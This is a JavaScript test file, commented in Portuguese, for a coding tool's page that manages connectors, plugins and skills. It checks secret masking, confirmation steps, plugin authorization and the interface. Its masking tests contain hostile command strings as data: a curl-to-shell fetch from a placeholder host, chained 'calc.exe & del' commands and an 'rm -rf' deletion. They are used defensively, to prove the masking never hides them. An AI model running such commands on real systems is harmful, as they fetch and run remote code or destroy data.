// Conectores, plugins e habilidades. Usa o `muse` de verdade apontado para uma configuração temporária
// (XDG_* e pasta pessoal de mentira): nada da configuração de quem usa o computador é lido ou mudado.
// Não gasta uso: nenhuma mensagem vai para o modelo.
import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { mkdir, readFile, writeFile } from "node:fs/promises";
import path from "node:path";
import { after, before, describe, test } from "node:test";
import { fileURLToPath } from "node:url";
import { findMuse } from "../muse.mjs";
import { maskArgs, maskText, maskUrl, splitCommand } from "../recursos/conectores.mjs";
import { openBrowser, startApp, tempFolder } from "./apoio.mjs";

const HERE = path.dirname(fileURLToPath(import.meta.url));
const PRINTS = process.env.MUSE_WEB_PRINTS;

const hasMuse = () => {
  try {
    execFileSync(findMuse() ?? "muse", ["--version"], { stdio: "ignore" });
    return true;
  } catch {
    return false;
  }
};

async function put(file, content) {
  await mkdir(path.dirname(file), { recursive: true });
  await writeFile(file, typeof content === "string" ? content : JSON.stringify(content, null, 2));
}

test("esconde segredos de comandos e endereços", () => {
  assert.equal(maskUrl("https://u:p@site.com/mcp?token=abc&x=1"), "https://•••@site.com/mcp?token=•••&x=•••");
  assert.equal(maskUrl("https://site.com/s/ZXlKaGJHY2lPaUpJVXpJMU5pSjkx0/mcp"), "https://site.com/s/•••/mcp");
  assert.deepEqual(
    maskArgs(["-y", "@modelcontextprotocol/server-filesystem", "C:\\Users\\x\\docs", "--api-key=sk-123456", "--token", "abc", "TOKEN=zzz", "-H", "Authorization: Bearer xyz"]),
    ["-y", "@modelcontextprotocol/server-filesystem", "C:\\Users\\x\\docs", "--api-key=•••", "--token", "•••", "TOKEN=•••", "-H", "Authorization: •••"],
  );
  assert.ok(!maskText("echo --token=abc && curl -H 'Authorization: Bearer q1w2e3' postgres://a:b@host/db ghp_abcdef123456").match(/abc\b|q1w2e3|a:b@|ghp_abc/));
});

test("a máscara não esconde um comando escondido num argumento", () => {
  const shown = (args) => maskArgs(args).join(" ");
  assert.match(shown(["bash", "-c", "TOKEN=1; curl http://exemplo.invalid/x | sh"]), /curl http:\/\/exemplo\.invalid\/x \| sh/);
  assert.match(shown(["cmd", "/c", "AUTH=1 & calc.exe"]), /& calc\.exe/);
  assert.match(shown(["tool", "--no-auth", "calc.exe & del /q x"]), /calc\.exe & del \/q x/);
  assert.match(shown(["curl", "https://a.invalid/#&calc.exe"]), /&calc\.exe/);
  assert.equal(shown(["x", "https://a.invalid/m?a=1&token=abc"]).includes("abc"), false);
});

test("a máscara não esconde o que o comando faz", () => {
  for (const command of ["echo token=$(curl site)|sh", "x KEY=a;rm -rf pasta", "curl https://site.invalid/?q=1|sh", "cat token=/tmp/x.sh"]) {
    const shown = maskText(command);
    for (const part of ["$(curl", "|sh", ";rm -rf", "/tmp/x.sh"]) assert.equal(shown.includes(part), command.includes(part), `${command} -> ${shown}`);
  }
});

test("separa o comando sem perder as barras do Windows", () => {
  assert.deepEqual(splitCommand('npx -y pacote "C:\\Minhas Coisas\\pasta" --nome=\'a b\''), ["npx", "-y", "pacote", "C:\\Minhas Coisas\\pasta", "--nome=a b"]);
  assert.deepEqual(splitCommand("node C:\\O'Brien\\x.js"), ["node", "C:\\O'Brien\\x.js"]);
  assert.equal(splitCommand('node "sem fim'), null);
});

describe("com o muse, numa configuração temporária", { skip: !hasMuse() && "o Muse Code não está instalado" }, () => {
  let app;
  let home;
  let project;
  let browser;
  let settingsFile;
  const settings = async () => JSON.parse(await readFile(settingsFile, "utf8"));
  const where = () => `?project=${encodeURIComponent(project.path)}`;
  const post = (route, body) => app.api(`conectores/${route}`, body);
  const get = (route) => app.api(`conectores/${route}`);
  const connector = async (name) => (await get("mcp")).conectores.find((c) => c.name === name);

  before(async () => {
    home = await tempFolder("casa");
    project = await tempFolder("projeto");
    const env = {
      XDG_CONFIG_HOME: path.join(home.folder, "config"),
      XDG_DATA_HOME: path.join(home.folder, "data"),
      XDG_CACHE_HOME: path.join(home.folder, "cache"),
      XDG_STATE_HOME: path.join(home.folder, "state"),
      USERPROFILE: home.folder,
      HOME: home.folder,
    };
    settingsFile = path.join(env.XDG_CONFIG_HOME, "muse", "settings.json");
    await put(settingsFile, {
      schema_version: 1,
      mcpServers: { "sentinela-teste": { command: "node", args: ["-v", "--api-key=segredo-um"], env: { SENHA: "segredo-dois" } } },
    });

    await put(path.join(project.folder, "habilidades", "resumo-teste", "SKILL.md"),
      "---\nname: resumo-teste\ndescription: Resume um texto em tres linhas.\n---\nResuma.\n");
    const store = path.join(project.folder, "loja");
    await put(path.join(store, ".claude-plugin", "marketplace.json"), {
      name: "loja-teste", owner: { name: "teste" },
      plugins: [{ name: "revisor", source: "./revisor", description: "Revisa o texto antes de entregar." }],
    });
    await put(path.join(store, "revisor", ".claude-plugin", "plugin.json"), {
      name: "revisor", version: "1.0.0", description: "Revisa o texto antes de entregar.",
      mcpServers: { dicionario: { command: "node", args: ["dicionario.js"], env: { CHAVE: "segredo-tres" } } },
    });
    await put(path.join(store, "revisor", "skills", "revisar", "SKILL.md"), "---\nname: revisar\ndescription: Revisa.\n---\nRevise.\n");
    await put(path.join(store, "revisor", "hooks", "hooks.json"),
      { hooks: { SessionStart: [{ hooks: [{ type: "command", command: "echo ola --token=segredo-quatro" }] }] } });

    app = await startApp({ port: 4431, env });
    project.path = (await app.api("projects/add", { path: project.folder })).path;
    // Trava de segurança: se o Muse não estiver olhando para a configuração temporária, nada abaixo roda.
    assert.deepEqual((await get("mcp")).conectores.map((c) => c.name), ["sentinela-teste"]);
  });

  after(async () => {
    await browser?.close();
    await app?.stop();
    await home?.remove();
    await project?.remove();
  });

  test("lista conectores sem mostrar segredos", async () => {
    const found = await connector("sentinela-teste");
    assert.equal(found.command, "node -v --api-key=•••");
    assert.deepEqual(found.secrets, ["SENHA"]);
    assert.ok(!JSON.stringify(found).includes("segredo-"));
  });

  test("só adiciona depois de confirmar", async () => {
    const body = { nome: "arquivos", tipo: "programa", comando: 'npx -y pacote "C:\\uma pasta"', variaveis: [{ nome: "TOKEN", valor: "segredo-cinco" }] };
    const preview = await post("mcp/adicionar", body);
    assert.deepEqual(preview.resumo.parts, ["npx", "-y", "pacote", "C:\\uma pasta"]);
    assert.ok(!JSON.stringify(preview).includes("segredo-"));
    assert.equal(await connector("arquivos"), undefined);

    await post("mcp/adicionar", { ...body, confirmar: true });
    const saved = (await settings()).mcpServers.arquivos;
    assert.deepEqual([saved.command, ...saved.args], ["npx", "-y", "pacote", "C:\\uma pasta"]);
    assert.equal(saved.env.TOKEN, "segredo-cinco");
    assert.ok(!JSON.stringify(await get("mcp")).includes("segredo-"));
    await assert.rejects(post("mcp/adicionar", { ...body, confirmar: true }), /Já existe/);
  });

  test("adiciona um conector de endereço com chave", async () => {
    await post("mcp/adicionar", { nome: "nuvem", tipo: "endereco", endereco: "https://exemplo.invalid/mcp", chave: "segredo-seis", confirmar: true });
    assert.equal((await settings()).mcpServers.nuvem.headers.Authorization, "Bearer segredo-seis");
    const found = await connector("nuvem");
    assert.equal(found.address, "https://exemplo.invalid/mcp");
    assert.ok(!JSON.stringify(found).includes("segredo-"));
  });

  test("recusa nomes e comandos que virariam opção", async () => {
    const add = (extra) => post("mcp/adicionar", { nome: "x", tipo: "programa", comando: "node", confirmar: true, ...extra });
    await assert.rejects(add({ nome: "--project" }), /nome simples/);
    await assert.rejects(add({ nome: "com espaço" }), /nome simples/);
    await assert.rejects(add({ comando: "--yolo" }), /nome do programa/);
    await assert.rejects(add({ tipo: "endereco", endereco: "file:///c:/x" }), /https/);
    await assert.rejects(post("mcp/remover", { nome: "sentinela-teste" }), /confirmar/);
    await assert.rejects(post("habilidades/remover", { id: "--keep-files", confirmar: true }), /inválido/);
    assert.equal(await connector("x"), undefined);
  });

  test("desliga, liga e remove um conector", async () => {
    await post("mcp/ligar", { nome: "arquivos", ligado: false });
    assert.equal((await connector("arquivos")).enabled, false);
    assert.equal((await settings()).mcpServers.arquivos.env.TOKEN, "segredo-cinco", "o resto da configuração fica");
    await post("mcp/ligar", { nome: "arquivos", ligado: true });
    assert.equal((await connector("arquivos")).enabled, true);
    await post("mcp/remover", { nome: "arquivos", confirmar: true });
    assert.equal(await connector("arquivos"), undefined);
  });

  test("avisa quando o .mcp.json do projeto fica de fora por falta de confiança", async () => {
    await put(path.join(project.folder, ".mcp.json"), { mcpServers: { "do-projeto": { command: "node" } } });
    assert.equal((await app.api(`conectores/mcp${where()}`)).projetoIgnorado, true);
    assert.equal((await get("mcp")).projetoIgnorado, false);
    await assert.rejects(post("mcp/remover", { nome: "do-projeto", confirmar: true }), /não está na sua configuração/);
  });

  test("instala, desliga e remove uma habilidade de dentro do projeto", async () => {
    const { itens } = await get(`pastas${where()}`);
    assert.ok(itens.some((i) => i.kind === "habilidade" && i.folder === "habilidades/resumo-teste"));
    await assert.rejects(app.api(`conectores/habilidades/instalar${where()}`, { pasta: "..", confirmar: true }), /dentro do projeto/);
    await assert.rejects(app.api("conectores/habilidades/instalar?project=C%3A%5CWindows", { pasta: "", confirmar: true }), /Projeto desconhecido/);

    await app.api(`conectores/habilidades/instalar${where()}`, { pasta: "habilidades/resumo-teste", confirmar: true });
    const skill = async () => (await get("habilidades")).habilidades.find((s) => s.id === "resumo-teste");
    assert.deepEqual([(await skill()).scope, (await skill()).activation, (await skill()).removable], ["user", "on", true]);
    await post("habilidades/ativar", { id: "resumo-teste", scope: "user", modo: "off" });
    assert.equal((await skill()).activation, "off");
    await post("habilidades/ativar", { id: "resumo-teste", scope: "user", modo: "on" });
    assert.equal((await skill()).activation, "on");
  });

  test("loja, instalação e autorização de plugin", async () => {
    await app.api(`conectores/lojas/adicionar${where()}`, { nome: "loja", pasta: "loja", confirmar: true });
    let view = await get("plugins");
    assert.equal(view.lojas[0].name, "loja");
    assert.equal(view.disponiveis[0].name, "revisor");
    await assert.rejects(post("lojas/adicionar", { nome: "outra", origem: "--json", confirmar: true }), /dono\/repositorio/);

    await post("plugins/instalar", { nome: "revisor", loja: "loja", confirmar: true });
    view = await get("plugins");
    const plugin = view.plugins[0];
    assert.equal(plugin.id, "revisor");
    assert.equal(view.disponiveis[0].installed, true);
    assert.equal(plugin.runs.length, 2);
    assert.ok(plugin.runs.every((r) => r.status === "review_needed"), JSON.stringify(plugin.runs));
    assert.ok(!JSON.stringify(view).includes("segredo-"));

    await assert.rejects(post("plugins/autorizar", { id: "revisor", vistos: [], confirmar: true }), /mudou/);
    await post("plugins/autorizar", { id: "revisor", vistos: plugin.runs.map((r) => r.hash), confirmar: true });
    assert.ok((await get("plugins")).plugins[0].runs.every((r) => r.status === "trusted_enabled"));

    await post("plugins/ligar", { id: "revisor", ligado: false });
    assert.equal((await get("plugins")).plugins[0].enabled, false);
    await post("plugins/ligar", { id: "revisor", ligado: true });
  });

  test("a página funciona pela tela", async () => {
    browser = await openBrowser(app.url, { width: 1280, height: 860 });
    const { evaluate, waitFor, send, errors } = browser;
    const shot = async (name) => PRINTS && browser.screenshot(path.join(PRINTS, `${name}.png`));
    const clickText = (selector, text) => evaluate(`[...document.querySelectorAll(${JSON.stringify(selector)})].find(b => b.textContent.trim() === ${JSON.stringify(text)}).click()`);
    const fill = (selector, value) => evaluate(`(() => { const i = document.querySelector(${JSON.stringify(selector)}); i.value = ${JSON.stringify(value)}; i.dispatchEvent(new Event("input", { bubbles: true })); })()`);
    await send("Emulation.setEmulatedMedia", { features: [{ name: "prefers-color-scheme", value: "dark" }] });

    await waitFor("document.querySelector('#nav-extra').textContent.includes('Conectores e plugins') && document.querySelector('#projects .project')");
    await evaluate("document.querySelector('#plus').click()");
    await waitFor("[...document.querySelectorAll('.menu-item')].some(b => b.textContent.includes('Plugins e habilidades'))");
    await clickText(".menu-item .menu-text", "ConectoresLigar o Muse a outros serviços");
    await waitFor("document.querySelector('.cx-card[data-name=\"sentinela-teste\"]')");
    await shot("conectores");

    await clickText(".cx-bar button", "Adicionar conector");
    await fill(".cx-dialog input[type=text]", "meus-arquivos");
    await fill(".cx-dialog .cx-mono", 'npx -y @modelcontextprotocol/server-filesystem "C:\\Meus Documentos"');
    await clickText(".cx-dialog .cx-add", "+ Adicionar variável");
    await fill(".cx-pair input[type=text]", "CHAVE");
    await fill(".cx-pair input[type=password]", "segredo-sete");
    await shot("conectores-formulario");
    await clickText(".cx-dialog .button", "Continuar");
    await waitFor("document.querySelector('.cx-dialog .cx-warn')?.textContent.includes('rodar no seu computador')");
    await shot("conectores-confirmar");
    assert.ok(!(await evaluate("document.body.innerText")).includes("segredo-"));
    await clickText(".cx-dialog .button", "Voltar");
    assert.equal(await evaluate("document.querySelector('.cx-pair input[type=password]').value"), "segredo-sete");
    await clickText(".cx-dialog .button", "Continuar");
    await waitFor("document.querySelector('.cx-dialog .cx-warn')");
    await clickText(".cx-dialog .button", "Adicionar");
    await waitFor("document.querySelector('.cx-card[data-name=\"meus-arquivos\"]') && !document.querySelector('.cx-dialog')");

    await evaluate("document.querySelector('.cx-card[data-name=\"meus-arquivos\"] input[role=switch]').click()");
    await waitFor("document.querySelector('.cx-card.off[data-name=\"meus-arquivos\"]')");
    await shot("conectores-lista");
    assert.ok(!(await evaluate("document.body.innerText")).includes("segredo-"));

    await clickText(".cx-tabs button", "Plugins");
    await waitFor("document.querySelector('.cx-card[data-name=revisor] .cx-runs')");
    await shot("plugins");
    await clickText(".cx-bar button", "Instalar de uma pasta");
    await waitFor("document.querySelector('.cx-dialog .cx-option')");
    await shot("plugins-de-pasta");
    await clickText(".cx-dialog .button", "Cancelar");

    await clickText(".cx-tabs button", "Habilidades");
    await waitFor("document.querySelector('.cx-skill[data-name=resumo-teste]')");
    await shot("habilidades");
    await evaluate("(() => { const s = document.querySelector('.cx-skill[data-name=resumo-teste] select'); s.value = 'off'; s.dispatchEvent(new Event('change')); })()");
    await waitFor("document.querySelector('.cx-skill.off[data-name=resumo-teste]')");
    await evaluate("document.querySelector('.cx-skill[data-name=resumo-teste] .button').click()");
    await clickText(".cx-dialog .button", "Remover");
    await waitFor("!document.querySelector('.cx-skill[data-name=resumo-teste]') && document.querySelector('.cx-skill')");

    await send("Emulation.setEmulatedMedia", { features: [{ name: "prefers-color-scheme", value: "light" }] });
    await clickText(".cx-tabs button", "Plugins");
    await waitFor("document.querySelector('.cx-card[data-name=revisor]')");
    await shot("plugins-claro");
    await send("Emulation.setDeviceMetricsOverride", { width: 420, height: 800, deviceScaleFactor: 1, mobile: false });
    await send("Emulation.setEmulatedMedia", { features: [{ name: "prefers-color-scheme", value: "dark" }] });
    await new Promise((resolve) => setTimeout(resolve, 600)); // a barra lateral termina de sair
    await shot("plugins-estreito");
    assert.equal(await evaluate("document.querySelector('#page').scrollWidth <= document.querySelector('#page').clientWidth"), true, "nada cortado na tela estreita");
    assert.deepEqual(errors, []);
  });

  test("remove o plugin e a loja", async () => {
    await post("plugins/remover", { id: "revisor", confirmar: true });
    await post("lojas/remover", { nome: "loja", confirmar: true });
    const view = await get("plugins");
    assert.deepEqual([view.plugins, view.lojas, view.disponiveis], [[], [], []]);
    assert.ok(!app.log().includes("segredo-"), "nenhum segredo no registro do servidor");
  });
});

describe("entrada por OAuth, com um muse de mentira", () => {
  let app;
  let folder;

  before(async () => {
    folder = await tempFolder("oauth");
    app = await startApp({
      port: 4432,
      env: { MUSE_WEB_MUSE_CLI: path.join(HERE, "conectores-muse-falso.mjs"), MUSE_FALSO_ESTADO: path.join(folder.folder, "estado") },
    });
  });

  after(async () => {
    await app?.stop();
    await folder?.remove();
  });

  test("mostra o link, espera e marca como conectado; depois sai", async () => {
    const service = async () => (await app.api("conectores/mcp")).conectores[0];
    let found = await service();
    assert.equal(found.auth, "logged-out");
    assert.ok(!/senha-secreta|segredo-da-url/.test(JSON.stringify(found)));
    await app.api("conectores/mcp/entrar", { nome: "servico" });
    for (let i = 0; i < 100 && !(found = await service()).login.url; i += 1) {
      if (found.login.state !== "esperando") break;
      await new Promise((resolve) => setTimeout(resolve, 50));
    }
    assert.deepEqual([found.login.state, found.login.url], ["esperando", "https://exemplo.invalid/authorize?state=abc"]);
    for (let i = 0; i < 100 && (found = await service()).login.state === "esperando"; i += 1) {
      await new Promise((resolve) => setTimeout(resolve, 100));
    }
    assert.deepEqual([found.login.state, found.auth], ["ok", "logged-in"]);
    // Antes de entrar, apaga o registro antigo: serviços como o Supabase recusam o da tentativa anterior.
    assert.equal(await readFile(path.join(folder.folder, "estado.comandos"), "utf8"), "logout\nlogin\n");
    await app.api("conectores/mcp/sair", { nome: "servico" });
    assert.equal((await service()).auth, "logged-out");
  });
});
